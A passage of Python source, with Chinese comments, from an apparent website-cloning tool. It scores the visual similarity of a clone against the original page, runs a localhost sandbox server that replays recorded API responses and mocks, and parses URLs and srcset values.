            n = len(buf_a)
            ma = sum(buf_a) / n
            mb = sum(buf_b) / n
            cov = 0.0
            va = 0.0
            vb = 0.0
            for a, b in zip(buf_a, buf_b):
                da = a - ma
                db = b - mb
                cov += da * db
                va += da * da
                vb += db * db
            if va < 4.0 and vb < 4.0:  # 双方均近似平坦(std < 2)
                r = 1.0 if abs(ma - mb) <= 4.0 else 0.0
            elif va < 4.0 or vb < 4.0:  # 一方有结构一方平坦
                r = 0.0
            else:
                r = cov / ((va * vb) ** 0.5)
                r = max(0.0, min(1.0, r))
            # 结构复杂的块权重更高(平坦块信息量低)
            w = 1.0 + min(va ** 0.5, 60.0) / 30.0
            scores.append(r * w)
            weights.append(w)
    return sum(scores) / max(sum(weights), 1e-6)


def _edge_iou(gray_a, gray_b, threshold=24) -> float:
    """边缘图 IoU(含 1px 膨胀容差): 版面结构(边框/文字块/图形轮廓)重合度。"""
    def mask(gray):
        edges = gray.filter(ImageFilter.FIND_EDGES)
        binary = edges.point(lambda p: 255 if p > threshold else 0)
        return binary.filter(ImageFilter.MaxFilter(3))  # 容忍 1px 位移错位
    ma, mb = mask(gray_a), mask(gray_b)
    ha, hb = ma.histogram(), mb.histogram()
    on_a, on_b = sum(ha[1:]), sum(hb[1:])
    if on_a == 0 and on_b == 0:
        return 1.0
    inter = sum(ImageChops.darker(ma, mb).histogram()[1:])
    union = on_a + on_b - inter
    return inter / max(union, 1)


def _seg_f64(arr, k):
    return arr[k * SCORE_SEGMENT:(k + 1) * SCORE_SEGMENT].astype(_np.float64)


def _ncc_prep_segments(arr_a, seg_count) -> list:
    return [_ncc_prep(_seg_f64(arr_a, k), SCORE_SEGMENT) for k in range(seg_count)]


def _ncc_finish_segments(preps, arr_b, lo, hi, content_h=None) -> list:
    return [_ncc_finish(preps[k], _seg_f64(arr_b, k), SCORE_SEGMENT,
                        valid_rows=None if content_h is None else content_h - k * SCORE_SEGMENT)
            for k in range(lo, hi)]


_REF_PREP: dict = {}   # (参考图内容 sha1, 画布高) -> 参考图侧评分中间量
_REF_PREP_MAX = 2
_REF_PREP_LOCK = threading.Lock()


def _ref_prep(key, padded_a, seg_count, pool):
    """参考图侧的边缘掩码/边缘像素数/NCC 去均值块: 修复循环中参考图固定, 复用。"""
    ck = (key, seg_count)
    with _REF_PREP_LOCK:
        hit = _REF_PREP.get(ck)
    if hit is not None:
        return hit
    arr_a = _np.asarray(padded_a.convert("L"))
    mask_job = pool.submit(_edge_masks, arr_a, seg_count)
    preps = _ncc_prep_segments(arr_a, seg_count)
    mask = mask_job.result()
    prep = (mask, mask.sum(axis=(1, 2)).tolist(), preps)
    with _REF_PREP_LOCK:
        _REF_PREP[ck] = prep
        while len(_REF_PREP) > _REF_PREP_MAX:
            _REF_PREP.pop(next(iter(_REF_PREP)))
    return prep


def _edge_iou_from(mask_a, on_a, arr_b, seg_count) -> list:
    mb = _edge_masks(arr_b, seg_count)
    on_b = mb.sum(axis=(1, 2)).tolist()
    inter = (mask_a & mb).sum(axis=(1, 2)).tolist()
    out = []
    for a, b, i in zip(on_a, on_b, inter):
        out.append(1.0 if a == 0 and b == 0 else i / max(a + b - i, 1))
    return out


def _edge_masks(arr, seg_count, threshold=24):
    """_edge_iou 中 mask() 的 numpy 向量化版, 全部分段一次算完。

    PIL 的 3×3 卷积(FIND_EDGES: 中心 8、邻域 -1)只算内部像素、1px 外框保留
    原值; MaxFilter(3) 按边缘像素复制扩边。旧版逐段 crop 后各自处理, 这里
    对 (段, 512, 512) 逐段做同样的边界处理, 段边界语义一致。整数核 × 整数像素无舍入, 钳制到
    0..255 后阈值化, 与 PIL 逐像素相同。"""
    g = arr.reshape(seg_count, SCORE_SEGMENT, SCORE_WIDTH)
    p = g.astype(_np.int16)
    h, w = SCORE_SEGMENT - 2, SCORE_WIDTH - 2
    neigh = (p[:, 0:h, 0:w] + p[:, 0:h, 1:w + 1] + p[:, 0:h, 2:w + 2]
             + p[:, 1:h + 1, 0:w] + p[:, 1:h + 1, 2:w + 2]
             + p[:, 2:h + 2, 0:w] + p[:, 2:h + 2, 1:w + 1] + p[:, 2:h + 2, 2:w + 2])
    edge = g > threshold   # 卷积不覆盖的 1px 外框: PIL 保留原像素值
    edge[:, 1:-1, 1:-1] = (8 * p[:, 1:h + 1, 1:w + 1] - neigh) > threshold   # 钳制后 >24 ⇔ 原值 >24
    q = _np.pad(edge, ((0, 0), (1, 1), (1, 1)), mode="edge")
    h, w = SCORE_SEGMENT, SCORE_WIDTH
    rows = q[:, 0:h, :] | q[:, 1:h + 1, :] | q[:, 2:h + 2, :]   # 可分离 3×3 最大值
    return rows[:, :, 0:w] | rows[:, :, 1:w + 1] | rows[:, :, 2:w + 2]


_SCORE_POOL = None
_SCORE_POOL_LOCK = threading.Lock()


def _score_pool():
    """评分内部并行用的小线程池(进程级复用; 调度器多 worker 并发评分时共享)。"""
    global _SCORE_POOL
    if _SCORE_POOL is None:
        with _SCORE_POOL_LOCK:
            if _SCORE_POOL is None:
                _SCORE_POOL = ThreadPoolExecutor(max_workers=4, thread_name_prefix="score")
    return _SCORE_POOL


_FIT_CACHE: "dict" = {}          # sha1(文件字节) -> 512 宽缩放结果(RGB), 插入序 LRU
_FIT_CACHE_MAX = 4
_FIT_CACHE_LOCK = threading.Lock()


def _decode_rgb(data: bytes):
    with Image.open(io.BytesIO(data)) as im:
        im.load()
        return im if im.mode == "RGB" else im.convert("RGB")


_FIT_HINTS: dict = {}   # 路径 -> (大小, mtime_ns): 仅用于决定是否投机解码


def _sha1(data: bytes) -> bytes:
    return hashlib.sha1(data).digest()   # sha1 对大缓冲区释放 GIL, 可与解码并行


def _stat_hint(path, size):
    try:
        return size, os.stat(path).st_mtime_ns
    except OSError:
        return None


def _load_fit_pair(path_a, path_b, prime_calibration=False):
    """两图 → ([512 宽缩放结果 ×2], 参考图内容 sha1, 校准预热任务或 None); 缩放
    结果与 _fit_width(Image.open(p).convert("RGB")) 逐像素一致。

    prime_calibration: 克隆图(path_b)未命中缓存而被整页解码时, 顺带用同一份解码
    结果算出像素校准的网格统计写入 pixel_calibrator 的内容缓存(同一 sha1 键),
    紧随其后的 divergent_cells 直接命中, 省掉对同一张图的二次整页 PNG 解码。
    预热是叶子任务, 结果与校准模块自行解码逐值一致(同一 RGB 图、同一函数)。

    - 内容寻址缓存: 以文件字节 sha1 为键缓存缩放结果。修复循环里原站参考图
      在每轮评分/校准后重评分/保真轨评分中反复出现(每任务 4~8 次), 命中后
      免去整页 PNG 解码 + 重采样; 键是内容哈希, 文件被改写即失效, 不会陈旧;
    - 未命中的图并行解码并各自单次 resize(PIL 的 PNG 解码/重采样在 C 层释放
      GIL; 两图未命中时解码与缩放整体并行);
    - 未见过的文件(路径+大小+mtime 提示)读盘后立即投机解码, 与 sha1 重叠。
    全部池任务都是叶子任务(编排在调用线程), 多个评分并发共享线程池不会死锁。"""
    pool = _score_pool()
    slots, pending = [None, None], []
    # 读盘后立即对"没见过的文件"投机解码, 与 sha1 重叠: 用 (路径, 大小, mtime)
    # 只作提示 —— 是否命中仍以内容哈希为准, 投机解码结果确定且与按需解码相同
    entries = []
    datas = [Path(p).read_bytes() for p in (path_a, path_b)]
    pads = _src_pad_heights(*(pixel_calibrator.image_size_of(d) for d in datas))
    for path, data in zip((path_a, path_b), datas):
        hint = _stat_hint(path, len(data))
        with _FIT_CACHE_LOCK:
            likely_hit = hint is not None and _FIT_HINTS.get(str(path)) == hint
        spec = None if likely_hit else pool.submit(_decode_rgb, data)
        entries.append((path, hint, data, spec, pool.submit(_sha1, data)))
    keys = []
    for i, (path, hint, data, spec, key_job) in enumerate(entries):
        key = key_job.result()
        keys.append(key)
        with _FIT_CACHE_LOCK:
            hit = _FIT_CACHE.get((key, pads[i]))
            if hint is not None:
                _FIT_HINTS[str(path)] = hint
                while len(_FIT_HINTS) > 64:
                    _FIT_HINTS.pop(next(iter(_FIT_HINTS)))
        if hit is not None:
            slots[i] = hit
        else:
            pending.append((i, key, spec or pool.submit(_decode_rgb, data)))
    # 单图缩放走一次 PIL resize(与基线逐值一致)。曾用横/纵分带并行加速这一步,
    # 但 PIL 的 im.resize 会按长宽比在内部自选先横后纵或先纵后横(超长页多为纵优先),
    # 手工两趟硬编码横优先, 8 位中间图取整次序不同 → 长页最多偏 8/通道, 破坏逐值
    # 等价闸门(见 tests/test_perf_equivalence)。不同 Pillow 版本的内部次序与并列
    # 判定各异, 无法稳定复刻, 故这一步保持单次 resize; 跨图解码并行、参考图缓存、
    # 评分/边缘/热力图三路并行等优化均不受影响。
    def _stage(i, key, fut):
        # 整页 RGB 解码结果只在此处经手(不留局部引用, 任务完成即释放几十 MB 缓冲)
        im = fut.result()
        prime = None
        if prime_calibration and i == 1:
            # 原站尺寸只读 PNG 头(校准以原站尺寸为网格基准, 克隆图不同尺寸时缩放对齐)
            prime = pool.submit(pixel_calibrator.prime_grid, key, im,
                                pixel_calibrator.image_size_of(entries[0][2]))
        return i, key, pool.submit(_fit_padded, im, pads[i]), prime

    staged = [_stage(i, key, fut) for i, key, fut in pending]
    prime_job = next((prime for _i, _k, _j, prime in staged if prime is not None), None)
    for i, key, job, _prime in staged:
        slots[i] = job.result()
        with _FIT_CACHE_LOCK:
            _FIT_CACHE.pop((key, pads[i]), None)
            _FIT_CACHE[(key, pads[i])] = slots[i]
            while len(_FIT_CACHE) > _FIT_CACHE_MAX:
                _FIT_CACHE.pop(next(iter(_FIT_CACHE)))
    return slots, (keys[0], pads[0]), prime_job


def _diff_image(ra, rb, y0, y1):
    """热力图 [y0, y1) 行: 逐像素运算, 分带结果拼接与整图一次算完相同。"""
    da, db = ra.crop((0, y0, SCORE_WIDTH, y1)), rb.crop((0, y0, SCORE_WIDTH, y1))
    difference = ImageChops.difference(da, db).convert("L")
    mask = difference.point(_DIFF_MASK_LUT)
    backdrop = db.point(_DIFF_DIM_LUT * 3).convert("RGB")
    red_layer = Image.new("RGB", da.size, (255, 0, 0))
    return Image.composite(red_layer, backdrop, mask)


def _write_diff(ra, rb, view_h, diff_path):
    _save_png_fast(_diff_image(ra, rb, 0, view_h), diff_path)


def _png_chunk(kind: bytes, body: bytes) -> bytes:
    return struct.pack(">I", len(body)) + kind + body + struct.pack(">I", zlib.crc32(kind + body))


def _sub_filtered(img) -> bytes:
    """PNG 扫描行(每行前置滤波类型 1 = Sub: 减左邻像素, bpp=3, uint8 回绕)。"""
    w, h = img.size
    rows = _np.asarray(img, dtype=_np.uint8).reshape(h, w * 3)
    raw = _np.empty((h, w * 3 + 1), dtype=_np.uint8)
    raw[:, 0] = 1
    raw[:, 1:4] = rows[:, :3]
    _np.subtract(rows[:, 3:], rows[:, :-3], out=raw[:, 4:])
    return raw.tobytes()


def _png_bytes(w, h, idat: bytes) -> bytes:
    return (b"\x89PNG\r\n\x1a\n"
            + _png_chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
            + _png_chunk(b"IDAT", idat)
            + _png_chunk(b"IEND", b""))


def _save_png_fast(img, path):
    """RGB 热力图快速 PNG 编码: 解码后像素与 PIL 保存逐字节相同, 文件编码不同。

    热力图在评分尾部关键路径上; PIL 默认档位编码 512×3200 噪声图 ~90ms。这里
    numpy 一次性做 Sub 滤波 + zlib 1 档压缩, ~25ms, 体积与 PIL 默认档相当。
    非 RGB/无 numpy 时回落 PIL。"""
    if _np is None or img.mode != "RGB":
        img.save(path)
        return
    w, h = img.size
    Path(path).write_bytes(_png_bytes(w, h, zlib.compress(_sub_filtered(img), 1)))


def _diff_band_deflate(ra, rb, y0, y1, last: bool):
    """分带热力图 → (Sub 滤波扫描行, 原始 deflate 片段)。

    各带独立压缩、非末带以 Z_SYNC_FLUSH 收尾(字节对齐、BFINAL=0), 末带
    Z_FINISH; 片段直接拼接即为合法 deflate 流(pigz 同款做法)。"""
    raw = _sub_filtered(_diff_image(ra, rb, y0, y1))
    comp = zlib.compressobj(1, zlib.DEFLATED, -15)
    return raw, comp.compress(raw) + comp.flush(zlib.Z_FINISH if last else zlib.Z_SYNC_FLUSH)


def _assemble_diff(jobs, view_h, diff_path):
    adler, parts = 1, []
    for job in jobs:
        raw, deflated = job.result()
        adler = zlib.adler32(raw, adler)
        parts.append(deflated)
    idat = b"\x78\x01" + b"".join(parts) + struct.pack(">I", adler & 0xFFFFFFFF)
    Path(diff_path).write_bytes(_png_bytes(SCORE_WIDTH, view_h, idat))


_DIFF_BAND_MIN_ROWS = 1024


_DIFF_MASK_LUT = [255 if p > 28 else 0 for p in range(256)]
_DIFF_DIM_LUT = [int(p * 0.45) for p in range(256)]


def compute_visual_similarity(image_a: Path, image_b: Path, diff_path: Path = None,
                              orig_text: str = "", clone_text: str = "",
                              prime_calibration: bool = False, seg_detail: bool = False) -> dict:
    """诚实相似度 v3。返回 {score, structure, edge, text, ..., warnings[]}。

    v3 相对 v2 的口径修正:
    - 等比缩放到 512 宽 + 纵向 512 分段比较(v2 把整页长图压成 512×512,
      长页纵向压缩数十倍, 细节差异不可见, 高度差异被拉伸掩盖);
    - 高度不一致时短图以底色补齐, 缺失/多余区域在结构与边缘通道真实失分;
    - 文本通道由召回改为 F2(多余错误文案也扣分)。
    score = 0.5*分段块级NCC + 0.3*分段边缘IoU + 0.2*文本F2(原站无文本时重分配)。
    prime_calibration: 评分解码克隆图时顺带预热像素校准网格缓存(见 _load_fit_pair),
    不改变任何返回值。
    """
    pool = _score_pool()
    text_job = pool.submit(_token_counts, orig_text, clone_text)   # 与解码重叠
    # 两图解码 + 缩放互不依赖: PIL 的 PNG 解码/重采样在 C 层释放 GIL, 并行执行
    (ra, rb), key_a, prime_job = _load_fit_pair(image_a, image_b, prime_calibration)
    h_a, h_b = ra.size[1], rb.size[1]
    height = max(h_a, h_b)
    seg_count = max(1, -(-height // SCORE_SEGMENT))
    canvas_h = seg_count * SCORE_SEGMENT
    ra, rb = _pad_pair(ra, rb, canvas_h)

    # 差异热力图与评分无数据依赖: 后台线程生成(含 PNG 编码), 与分段计算重叠
    view_h = min(height, canvas_h)
    diff_job = diff_bands = None
    if diff_path is not None:
        if _np is not None and view_h >= _DIFF_BAND_MIN_ROWS:
            # 长页热力图按行分 3 带并行(逐像素运算 + 分片 deflate), 主线程拼装
            cuts = [view_h * k // 3 for k in range(4)]
            diff_bands = [pool.submit(_diff_band_deflate, ra, rb, cuts[k], cuts[k + 1], k == 2)
                          for k in range(3)]
        else:
            diff_job = pool.submit(_write_diff, ra, rb, view_h, diff_path)

    s_sum = e_sum = w_sum = 0.0
    segs = []
    if _np is not None:
        arr_b = _np.asarray(rb.convert("L"))
        # 参考图侧中间量(边缘掩码/NCC 去均值块)按内容缓存; 克隆图侧边缘 /
        # NCC(分两半)/ 热力图 三路并行, numpy 大数组运算释放 GIL
        mask_a, on_a, preps = _ref_prep(key_a, ra, seg_count, pool)
        edge_job = pool.submit(_edge_iou_from, mask_a, on_a, arr_b, seg_count)
        half = (seg_count + 1) // 2
        content_h = height if getattr(config, "SCORE_EXCLUDE_PAD", True) else None
        ncc_jobs = [pool.submit(_ncc_finish_segments, preps, arr_b, lo, hi, content_h)
                    for lo, hi in ((0, half), (half, seg_count)) if hi > lo]
        nccs = [v for job in ncc_jobs for v in job.result()]
        edges = edge_job.result()
        for k in range(seg_count):   # 累加次序与旧版一致(浮点结果逐位相同)
            w = FIRST_SEGMENT_WEIGHT if k == 0 else 1.0
            s_sum += w * nccs[k]
            e_sum += w * edges[k]
            w_sum += w
            segs.append((round(float(nccs[k]), 3), round(float(edges[k]), 3)))
    else:  # pragma: no cover
        ga, gb = ra.convert("L"), rb.convert("L")
        for k in range(seg_count):
            box = (0, k * SCORE_SEGMENT, SCORE_WIDTH, (k + 1) * SCORE_SEGMENT)
            sa, sb = ga.crop(box), gb.crop(box)
            w = FIRST_SEGMENT_WEIGHT if k == 0 else 1.0
            s_sum += w * _block_ncc(sa, sb, size=SCORE_SEGMENT)
            e_sum += w * _edge_iou(sa, sb)
            w_sum += w
    if diff_job is not None:
        diff_job.result()   # 传播热力图写盘异常(与旧版同步写入语义一致)
    if diff_bands is not None:
        _assemble_diff(diff_bands, view_h, diff_path)
    if prime_job is not None:
        with suppress(Exception):   # 预热失败只影响速度, 校准会自行解码
            prime_job.result()
    structure = s_sum / w_sum
    edge = e_sum / w_sum
    n_a, n_b, inter = text_job.result()   # 原站指纹只算一次
    has_text_source = n_a > 0
    if has_text_source:
        text, recall, precision = _f_from_counts(n_a, n_b, inter)
    else:
        text = recall = precision = 1.0

    if has_text_source:
        score = 100.0 * (0.5 * structure + 0.3 * edge + 0.2 * text)
    else:
        score = 100.0 * (0.6 * structure + 0.4 * edge)
    h_ratio = min(h_a, h_b) / max(h_a, h_b, 1)

    warnings = []
    if has_text_source and recall < 0.5:
        warnings.append(f"可见文本召回率仅 {recall:.0%}: 克隆页缺失原站文字内容(常见于跨域 iframe 未克隆或 JS 渲染失败)")
    if has_text_source and precision < 0.5 <= recall:
        warnings.append(f"可见文本精确率仅 {precision:.0%}: 克隆页多出大量原站没有的文字(兜底壳/报错/未隐藏模板)")
    if h_ratio < 0.7:
        warnings.append(f"页面高度比仅 {h_ratio:.0%}: 克隆页与原站整页长度差异显著(区域缺失或重复)")
    if edge < 0.4:
        warnings.append(f"边缘结构 IoU 仅 {edge:.0%}: 版面骨架差异显著")
    if structure < 0.5:
        warnings.append(f"块级结构相关性仅 {structure:.0%}: 存在大面积错位/缺失区域")

    out = {
        "score": round(max(0.0, min(100.0, score)), 1),
        "structure": round(structure, 3),
        "edge": round(edge, 3),
        "text": round(text, 3),
        "text_recall": round(recall, 3),
        "text_precision": round(precision, 3),
        "height_ratio": round(h_ratio, 3),
        "segments": seg_count,
        "scoring": "v3-segmented",
        "warnings": warnings,
    }
    if seg_detail:   # 逐 512 段 (块级NCC, 边缘IoU): 定位失分落在整页哪一段(探针诊断用, 默认不加键, 基线等价闸门不变)
        out["seg_detail"] = segs
    return out


def write_diff_preview(image_a: Path, image_b: Path, diff_path: Path) -> None:
    """只生成差异热力图(不评分)。修复循环的中间轮不写热力图, 收敛后调用一次:
    两张图的 512 宽缩放结果都在内容缓存里(刚评过分), 这里不触发任何 PNG 解码。
    像素与 compute_visual_similarity(diff_path=...) 产出的热力图逐值一致。"""
    pool = _score_pool()
    (ra, rb), _key_a, _job = _load_fit_pair(image_a, image_b)
    height = max(ra.size[1], rb.size[1])
    seg_count = max(1, -(-height // SCORE_SEGMENT))
    canvas_h = seg_count * SCORE_SEGMENT
    ra, rb = _pad_pair(ra, rb, canvas_h)
    view_h = min(height, canvas_h)
    if _np is not None and view_h >= _DIFF_BAND_MIN_ROWS:
        cuts = [view_h * k // 3 for k in range(4)]
        bands = [pool.submit(_diff_band_deflate, ra, rb, cuts[k], cuts[k + 1], k == 2)
                 for k in range(3)]
        _assemble_diff(bands, view_h, diff_path)
    else:
        _write_diff(ra, rb, view_h, diff_path)


class _SandboxHandler(SimpleHTTPRequestHandler):
    """工作空间沙盒服务器: 静态文件 + VCR 网络磁带 + mock 动态接口。

    供给优先级: 磁带(全量 XHR/fetch 录制, 保真) → Mock(表单接口) →
    静态文件 → SPA 文档兜底。与生成的 Flask 子工程 dispatch 语义对齐。"""

    def __init__(self, *args, directory=None, mocks=None, tape=None, **kwargs):
        self._mocks = mocks or []
        self._tape = tape or []
        super().__init__(*args, directory=directory, **kwargs)

    def log_message(self, format, *args):
        return  # 静默

    def _mock_for(self, method: str):
        target = "/" + (self.path or "/").split("?", 1)[0].strip("/")
        entry = self._match_mock_path(target, method)
        if entry is None and "undefined/" in target:
            # 运行时基地址拼接漂移(BASE 为 undefined 被拼进 URL):
            # 折叠 undefined 段后按录制接口匹配
            collapsed = "/" + re.sub(r"(^|/)undefined(/|$)", "/", target).strip("/")
            entry = self._match_mock_path(collapsed, method)
        if entry is None:
            # 段对齐后缀匹配: 页面目录/undefined 等垃圾前缀叠加时,
            # 录制接口路径作为后缀命中即返回
            entry = self._match_mock_suffix(target, method)
        return entry

    def _match_mock_suffix(self, target: str, method: str):
        req_segs = [s for s in target.split("/") if s]
        best, best_len = None, 0
        for entry in self._mocks:
            segs = [s for s in str(entry.get("path") or "").split("/") if s]
            if len(segs) >= best_len and len(req_segs) > len(segs) \
                    and req_segs[-len(segs):] == segs:
                if str(entry.get("method", "GET")).upper() == method:
                    return entry
                best, best_len = entry, len(segs)
        return best

    def _req_body(self) -> bytes:
        """当前请求体(只读一次, 供按请求指纹挑录制用)。"""
        cached = getattr(self, "_req_body_cache", None)
        if cached is None or cached[0] is not self.headers:   # 长连接上一个实例会处理多个请求
            data = b""
            with suppress(Exception):
                n = int(self.headers.get("Content-Length") or 0)
                if 0 < n <= 262144:
                    data = self.rfile.read(n)
            cached = self._req_body_cache = (self.headers, data)
        return cached[1]

    def _pick(self, cands: list):
        """同方法同路径有多条录制时按请求指纹挑最像的(见 core/clone/api_match.py)。"""
        if len(cands) <= 1:
            return cands[0] if cands else None
        return pick_entry(cands, urlsplit(self.path or "/").query, self._req_body())

    def _match_mock_path(self, target: str, method: str):
        loose, same = None, []
        for entry in self._mocks:
            if "/" + str(entry.get("path") or "").strip("/") != target:
                continue
            if str(entry.get("method", "GET")).upper() == method:
                same.append(entry)
            elif loose is None:
                loose = entry
        return self._pick(same) if same else loose

    def _serve_mock(self, method: str) -> bool:
        # 文档导航(Accept 以 text/html 开头)永不走 Mock —— 与磁带同一条边界。
        # 根路径带查询串的接口(api.example.com/?functionId=...)录成 path="/" 的
        # Mock 后, 会把入口页本身抢答成 JSON(真实语料: 交互轨整页渲染成接口响应)
        if (self.headers.get("Accept") or "").startswith("text/html"):
            return False
        entry = self._mock_for(method)
        if entry is None:
            return False
        try:
            body = str(entry.get("response_body") or "").encode("utf-8")
        except (ValueError, TypeError):
            body = b""
        try:
            self.send_response(int(entry.get("status") or 200))
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("X-Mock-Api", "local-sandbox")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass
        return True

    _TAPE_SKIP_EXT = {".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg",
                      ".woff", ".woff2", ".ttf", ".ico", ".map", ".mp4", ".webm"}

    def _tape_for(self, method: str):
        """VCR 磁带匹配(W3 安全协商版): 仅 path+query 精确 → path 精确。

        - 文档导航(Accept 以 text/html 开头)永不走磁带 —— W2 教训;
        - x-component(RSC 导航载荷)只在请求方明确要它时供给:
          Next 客户端路由的 RSC fetch 自带 Accept: text/x-component,
          这是载荷与导航的天然安全边界(W3 变体);
        - 静态扩展名一律绕行磁带(资源字节以磁盘为准)。"""
        if not self._tape:
            return None
        method = method.upper()
        split = urlsplit(self.path or "/")
        path, query = split.path or "/", split.query
        if os_ext(path) in self._TAPE_SKIP_EXT:
            return None
        accept = (self.headers.get("Accept") or "")
        if accept.startswith("text/html"):
            return None
        accept_rsc = "text/x-component" in accept
        exact, loose = [], []
        for e in self._tape:
            if e.get("method", "GET").upper() != method or e.get("path") != path:
                continue
            if "x-component" in (e.get("content_type") or "") and not accept_rsc:
                continue   # RSC 载荷只供给明确索要它的路由 fetch
            loose.append(e)
            if (e.get("query") or "") == query:
                exact.append(e)
        # 查询串精确的优先; 同一层有多条(同接口不同请求体/不同参数)时按请求指纹挑最像的
        return self._pick(exact) if exact else self._pick(loose)

    def _serve_tape(self, method: str) -> bool:
        entry = self._tape_for(method)
        if entry is None:
            return False
        try:
            body = str(entry.get("response_body") or "").encode("utf-8")
        except (ValueError, TypeError):
            body = b""
        try:
            self.send_response(int(entry.get("status") or 200))
            self.send_header("Content-Type",
                             str(entry.get("content_type") or "application/json"))
            self.send_header("X-VCR-Tape", "1")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            with suppress((BrokenPipeError, ConnectionResetError)):  # type: ignore[arg-type]
                self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass
        return True

    def do_GET(self):
        if self._serve_tape("GET"):
            return
        if self._serve_mock("GET"):
            return
        # SPA 兜底: 缺失的文档型路径回落入口 HTML —— 客户端路由/重定向
        # (locale 判断/frame-busting 落到未捕获路径)在回放时才有目标页,
        # 交给 SPA 路由器自行渲染, 而不是 404 白屏
        try:
            clean = self.path.split("?", 1)[0].split("#", 1)[0]
            fs_path = Path(self.translate_path(clean))
            if not fs_path.exists() and not os_ext(clean):
                probe = fs_path
                root = Path(self.directory).resolve()
                entry = None
                while True:
                    cand = (probe if probe.is_dir() else probe.parent) / "index.html"
                    if cand.is_file():
                        entry = cand
                        break
                    if probe.parent == root.parent or probe == root:
                        break
                    probe = probe.parent
                if entry is None:
                    entry = root / "index.html"
                if entry.is_file():
                    data = entry.read_bytes()
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.send_header("Content-Length", str(len(data)))
                    self.send_header("X-Sandbox-Fallback", "1")
                    self.end_headers()
                    with suppress((BrokenPipeError, ConnectionResetError)):
                        self.wfile.write(data)
                    return
        except Exception:
            pass
        super().do_GET()

    def do_POST(self):
        if self._serve_tape("POST"):
            return
        if self._serve_mock("POST"):
            return
        self.send_error(404, "Not Cloned (POST)")

    def do_PUT(self):
        if self._serve_tape("PUT"):
            return
        if self._serve_mock("PUT"):
            return
        self.send_error(404, "Not Cloned (PUT)")

    def do_PATCH(self):
        if self._serve_tape("PATCH"):
            return
        if self._serve_mock("PATCH"):
            return
        self.send_error(404, "Not Cloned (PATCH)")

    def do_DELETE(self):
        if self._serve_tape("DELETE"):
            return
        if self._serve_mock("DELETE"):
            return
        self.send_error(404, "Not Cloned (DELETE)")


class _LocalPreviewServer:
    """工作空间临时沙盒服务器(静态 + Mock, 视觉比对用)。"""

    def __init__(self, root: Path, use_tape: bool = False):
        mocks = []
        mock_file = root / "mock_data.json"
        if mock_file.is_file():
            try:
                data = json.loads(mock_file.read_text(encoding="utf-8"))
                if isinstance(data, list):
                    mocks = data
            except (OSError, ValueError):
                mocks = []
        tape = []
        tape_file = root / "net_tape.json"
        if use_tape and tape_file.is_file():
            try:
                data = json.loads(tape_file.read_text(encoding="utf-8"))
                if isinstance(data, list):
                    tape = data
            except (OSError, ValueError):
                tape = []
        handler = partial(_SandboxHandler, directory=str(root),
                          mocks=mocks, tape=tape)
        self._httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        self.port = self._httpd.server_address[1]
        self._thread = threading.Thread(target=self._httpd.serve_forever, daemon=True)

    def start(self):
        self._thread.start()

    def stop(self):
        with suppress(Exception):
            self._httpd.shutdown()
            self._httpd.server_close()


def _fmt_size(num: float):
    for unit in ("B", "KB", "MB"):
        if num < 1024 or unit == "MB":
            return f"{num:.1f} {unit}" if unit != "B" else f"{int(num)} B"
        num /= 1024
    return f"{num:.1f} MB"


def os_ext(path: str) -> str:
    """提取小写扩展名(含点); 先剥离 ;jsessionid 等路径参数。"""
    return os.path.splitext(smart_downloader.strip_path_params(path))[1].lower()


# ---------------------------------------------------------------------------
# URL 快速路径: 引擎每任务对上千个资源 URL 反复 urljoin/urlsplit(CSS 引用、
# srcset、替换表变体), urllib 每次调用 ~10µs。对"严格形态"的绝对 http(s) URL
# (小写 scheme、ASCII 主机、路径/查询只含安全字符、无 ; # 空白/控制字符),
# urljoin(base, url) 的所有分支都原样返回 url, urlsplit 的切分也可直接定位;
# 其余一律回落 urllib, 语义不变(差分模糊测试覆盖)。
# ---------------------------------------------------------------------------
_STRICT_ABS_URL_RE = re.compile(
    r"(https?)://([A-Za-z0-9.\-]+(?::[0-9]*)?)"
    r"(/[A-Za-z0-9._~!$&'()*+,=:@%/\-]*)?(?:\?[A-Za-z0-9._~!$&'()*+,=:@%/?\-]*)?\Z")


def _urljoin(base: str, url: str) -> str:
    if base and url and _STRICT_ABS_URL_RE.match(url) and not url.endswith("?"):
        return url
    return urljoin(base, url)


def _split_scheme_netloc_path(url: str):
    """(scheme, netloc, path) —— 与 urlsplit(url) 对应字段一致。"""
    m = _STRICT_ABS_URL_RE.match(url)
    if m:
        return m.group(1), m.group(2), m.group(3) or ""
    parts = urlsplit(url)
    return parts.scheme, parts.netloc, parts.path


# ---------------------------------------------------------------------------
# srcset / image-set 解析
# ---------------------------------------------------------------------------
_SRCSET_URL_RE = re.compile(r"[\s,]*([^\s]+)")


def _srcset_entries(value: str):
    """按 HTML 规范切 srcset: URL 是一段非空白(内部逗号属于 URL, 只剥尾逗号),
    描述符读到括号外的逗号为止。按逗号粗切会把 WordPress/Jetpack 的
    `?resize=150,100 150w` 切成 `?resize=150` 与 `100 150w`, 改写后留下
    `x.jpg,100` 这种 404 候选, 整张图在克隆里裂掉。"""
    entries = []
    text = value or ""
    pos, n = 0, len(text)
    while pos < n:
        m = _SRCSET_URL_RE.match(text, pos)
        if not m:
            break
        url = m.group(1)
        pos = m.end()
        desc = ""
        if url.endswith(","):
            url = url.rstrip(",")
        else:
            depth, start = 0, pos
            while pos < n:
                ch = text[pos]
                if ch == "(":
                    depth += 1
                elif ch == ")":
                    depth = max(0, depth - 1)
                elif ch == "," and depth == 0:
                    break
                pos += 1
            desc = text[start:pos]
            pos += 1
        if not url:
            continue
        width = 1
        tokens = desc.split()
        if tokens:
            digits = tokens[0].lower().rstrip("wx")
            if digits.isdigit():
                width = int(digits) or 1
        entries.append((url, width))
    return entries


def _parse_best_srcset(value: str, base_url: str):
    entries = _srcset_entries(value)
    candidates, best, best_width = [], None, -1
    for url, width in entries:
        if not url or url.startswith(ASSET_SKIP_PREFIXES):
            continue
        absolute = _urljoin(base_url, url)
        if not absolute.startswith(("http://", "https://")):
            continue
        candidates.append(absolute)
        if width > best_width:
            best_width, best = width, absolute
    return best, candidates


